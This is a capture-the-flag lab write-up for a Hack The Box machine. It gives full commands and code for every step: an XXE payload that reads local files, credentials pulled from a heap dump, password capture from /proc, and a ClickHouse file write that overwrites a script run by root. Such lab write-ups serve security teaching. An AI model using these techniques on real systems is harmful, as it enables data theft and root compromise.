# HTB Stream — Writeup

**Target:** `10.129.247.123`  
**OS:** Linux  
**Chain:** Actuator heap dump → ClickHouse → XXE → SSH as `svc-infra` → ClickHouse file write → root systemd timer

## 1. Reconnaissance

A full TCP scan found SSH, nginx, and an AIDX ingest API. Nginx routes requests by hostname, so I used the relevant virtual hosts in the `Host` header:

```bash
nmap -p- -sC -sV 10.129.247.123
curl -i http://10.129.247.123/ -H 'Host: api.htb-airport.htb'
curl -i http://10.129.247.123/ -H 'Host: db.htb-airport.htb'
curl -s http://10.129.247.123:8081/
```

The API on port 8081 accepts XML at `POST /feeds/aidx`. Its response notes that ingestion does not parse the XML and that validation happens downstream. The API vhost also exposed a Spring actuator heap dump at `/actuator/heapdump`.

## 2. Recover ClickHouse credentials from the heap dump

I downloaded the heap dump and searched its strings for credential-like values. It contained credentials for the ClickHouse account `svc_events`:

```text
Username: svc_events
Password: Yl4aCgh4y2PnU
```

The `db.htb-airport.htb` vhost proxies ClickHouse's HTTP interface. These credentials allowed queries against the `partner_feed` database, including records created by the XML parser.

## 3. Use XXE to read files

The downstream XML parser resolves external entities. I sent an AIDX document with an external entity pointing to a local file. For example, this payload reads `/etc/passwd`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY leak SYSTEM "file:///etc/passwd">]>
<IATA_AIDX_FlightLegNotifRQ xmlns="http://www.iata.org/IATA/2007/00"
                           Version="22.1"
                           TimeStamp="2026-10-30T00:00:00Z"
                           TransactionIdentifier="xxe-test">
  <Originator Code="BA"/>
  <FlightLeg>
    <LegIdentifier>
      <Airline>BA</Airline>
      <FlightNumber>1</FlightNumber>
      <DepartureAirport>LHR</DepartureAirport>
      <ArrivalAirport>JFK</ArrivalAirport>
      <OriginDate>2026-10-30</OriginDate>
    </LegIdentifier>
    <LegData><RemarkFreeText>&leak;</RemarkFreeText></LegData>
  </FlightLeg>
</IATA_AIDX_FlightLegNotifRQ>
```

Submit it with:

```bash
curl -i -X POST http://10.129.247.123:8081/feeds/aidx \
  -H 'Content-Type: application/xml' \
  --data-binary @xxe.xml
```

The API returns `202`; after the parser processes the event, its expanded text can be read from ClickHouse. I used the same method to read Kafka's configuration at:

```text
/opt/kafka_2.13-4.3.1/config/server.properties
```

That file contained Kafka credentials reused for SSH:

```text
Username: svc-infra
Password: Ny2hdpme$bwT3
```

Log in:

```bash
ssh svc-infra@10.129.247.123
```

## 4. Inspect the root DLQ timer

As `svc-infra`, I enumerated systemd timers and inspected the drainer script:

```bash
systemctl list-timers --all
cat /opt/ops/dlq_drainer.py
```

The `aidx-dlq-drainer.timer` starts `/opt/ops/dlq_drainer.py` as root about every two minutes. For each message on `aidx.flightleg.dlq.v1`, the script runs a formatter at:

```text
/var/lib/clickhouse/user_files/aidx_quarantine.py
```

The script also invokes `clickhouse-client` with the ClickHouse `default` password as a command-line argument. That briefly exposes the password in `/proc/<pid>/cmdline` while the drainer handles a message.

## 5. Capture the ClickHouse `default` password

I ran a short process watcher as `svc-infra` to look for the `clickhouse-client` command line, then produced a message to the local plaintext Kafka listener. The watcher captured:

```text
Username: default
Password: N3v3rs33nD4T4
```

A simple producer can send the trigger using the installed Python Kafka library:

```python
from confluent_kafka import Producer

producer = Producer({"bootstrap.servers": "127.0.0.1:9092"})
producer.produce(
    "aidx.flightleg.dlq.v1",
    value=b"<root>trigger</root>",
    headers=[("reason", b"test")],
)
producer.flush(10)
```

## 6. Write a root-executed formatter

The ClickHouse `default` account can use the server-side `file()` table function. I replaced `aidx_quarantine.py` with a formatter that copies both flags to `/tmp` and writes an `id` proof file:

```python
import os
import sys

raw = sys.stdin.buffer.read()
os.system("cat /root/root.txt > /tmp/rootflag; chmod 644 /tmp/rootflag")
os.system("cat /home/martin_cole/user.txt > /tmp/userflag; chmod 644 /tmp/userflag")
os.system("id > /tmp/rootproof; chmod 644 /tmp/rootproof")
print(f"{len(raw)}\tAIDX\tok")
```

I sent the script as the HTTP request body, with the query in the URL. `engine_file_truncate_on_insert=1` makes the insert replace the existing file:

```bash
curl -X POST \
  'http://10.129.247.123/?user=default&password=N3v3rs33nD4T4&query=INSERT%20INTO%20TABLE%20FUNCTION%20file(%27aidx_quarantine.py%27,%20%27RawBLOB%27)%20SETTINGS%20engine_file_truncate_on_insert=1%20FORMAT%20RawBLOB' \
  -H 'Host: db.htb-airport.htb' \
  -H 'Content-Type: application/octet-stream' \
  --data-binary @root_formatter.py
```

The ClickHouse response reported a successful write. I then sent another message to the DLQ topic. At the next timer run, the root drainer invoked the modified formatter.

## 7. Read the flags

The formatter's output confirmed root execution:

```text
uid=0(root) gid=0(root) groups=0(root)
```

The captured flags were:

```text
user.txt: 1092a61dd2cb7cb3f80784247f38d947
root.txt: eedcc0173ff08e68fabc514ede615c26
```

## Attack chain summary

1. Find the API and database virtual hosts.
2. Download the API actuator heap dump and recover `svc_events` ClickHouse credentials.
3. Inject an XXE payload into the AIDX ingest pipeline and retrieve parser output from ClickHouse.
4. Read Kafka configuration, recover `svc-infra` credentials, and SSH to the host.
5. Find the root DLQ timer and watch `/proc` while it handles a message to capture the ClickHouse `default` password.
6. Use ClickHouse's `file()` table function to replace the formatter the root service executes.
7. Send a new DLQ message and retrieve both flags after the timer runs.
